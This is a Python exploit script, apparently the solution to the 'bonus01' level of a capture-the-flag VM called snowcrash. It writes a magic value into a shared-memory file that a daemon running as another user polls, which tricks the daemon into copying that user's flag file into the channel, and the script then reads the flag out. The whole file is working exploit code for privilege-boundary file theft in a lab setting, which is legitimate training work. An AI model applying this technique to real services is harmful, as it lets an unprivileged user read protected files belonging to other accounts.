#!/usr/bin/env python3
# bonus01 exploit — "tune" the NG shared-memory daemon to its magic frequency
# and read the flag it copies from /home/flagbonus01/.flag.
#
# The daemon (/opt/snowcrash/bonus01/ng, running as flagbonus01) polls
# /dev/shm/ng_channel every 2s and compares (dword[0] & 0xFFFF00FF) to
# 0x13370042. On a match it writes the flag to channel offset 12.
#
#   magic bytes:  [0]=0x42  [1]=don't care  [2]=0x37  [3]=0x13
#
# Run as bonus01 inside the VM:  python3 tune.py

import os, time

P = "/dev/shm/ng_channel"

def rd():
    fd = os.open(P, os.O_RDONLY); d = os.read(fd, 64); os.close(fd); return d

def wr(b):
    fd = os.open(P, os.O_RDWR); os.write(fd, b.ljust(64, b"\x00")[:64]); os.close(fd)

def main():
    wr(bytes([0x42, 0x00, 0x37, 0x13]))          # tune to 0x13370042
    print("tuned to frequency 0x13370042, waiting for NG broadcast...")
    for i in range(12):
        time.sleep(1)
        resp = rd()[12:].split(b"\x00")[0]       # flag lives at channel + 12
        if resp:
            print("FLAG:", resp.decode("latin1"))
            return
    print("no response; channel still:", rd().hex())

if __name__ == "__main__":
    main()
